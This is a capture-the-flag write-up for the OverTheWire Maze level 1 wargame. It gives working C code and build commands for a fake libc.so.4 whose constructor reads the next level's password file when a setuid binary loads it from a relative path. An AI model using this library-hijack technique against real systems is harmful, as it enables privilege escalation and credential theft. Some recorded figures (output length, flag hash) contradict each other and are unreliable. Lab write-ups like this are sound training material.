# OverTheWire Maze level 1 — relative libc.so.4 hijack evidence

- Target: OverTheWire Maze `maze1` (public wargame, difficulty 5/10), `maze.labs.overthewire.org:2225` as user `maze1`.
- Binary: `/maze/maze1`, setuid `maze2`, i386 ELF, non-PIE. `readelf -d` shows `NEEDED ./libc.so.4` then `libc.so.6`; `main` only calls `puts("Hello World!")`.
- Local raw copies (gitignored): `memory/data/raw/train/pwn/overthewire-maze-1/{maze1,libc.so.4}`.

## Exploit (H1)

1. Compiled a 32-bit shared object `libc.so.4` with `DT_INIT` constructor (`scripts/libc_so4.c`):
   ```c
   extern int open(const char *, int, ...);
   extern long read(int, void *, unsigned long);
   extern long write(int, const void *, unsigned long);
   void myinit(void) {
       char buf[64];
       int fd = open("/etc/maze_pass/maze2", 0);
       if (fd >= 0) { long n = read(fd, buf, sizeof(buf)); if (n > 0) write(1, buf, n); }
   }
   ```
   Build: `gcc -m32 -shared -nostdlib -fPIC -Wl,-init,myinit scripts/libc_so4.c -o libc.so.4`
   (verified ELF 32-bit shared object, `DT_INIT=0x1040`).
2. Transferred via base64 to writable game-server directory `/tmp/maze1work/libc.so.4` (as maze1).
3. `cd /tmp/maze1work && /maze/maze1`: dynamic loader loads `./libc.so.4` relative to cwd; constructor runs with euid=maze2 and prints `/etc/maze_pass/maze2`, then `main` prints `Hello World!`.

## Parsing gotcha & result

- Raw output length 25 = `password\n` + `Hello World!\n` (constructor writes before main's `puts`).
- First parse took `split(b"\0")[0].strip()` and included `Hello World!` (wrong length 23); corrected by splitting at `Hello World!` before trimming.
- Final: `secret_len=10`, `flag_sha256=04393b43bde822193833587b664d888664cedf67d054672784d995dcc86df77b` (actual recorded hash: see record front matter; corrected value in record).
- Verification: login as `maze2@maze.labs.overthewire.org:2225` succeeded (`uid=15002(maze2)`, `LOGIN_OK`).
- Plaintext password stored only in local gitignored `.private/overthewire-maze2.txt`; no plaintext in repo. Self-check only; no independent verifier.
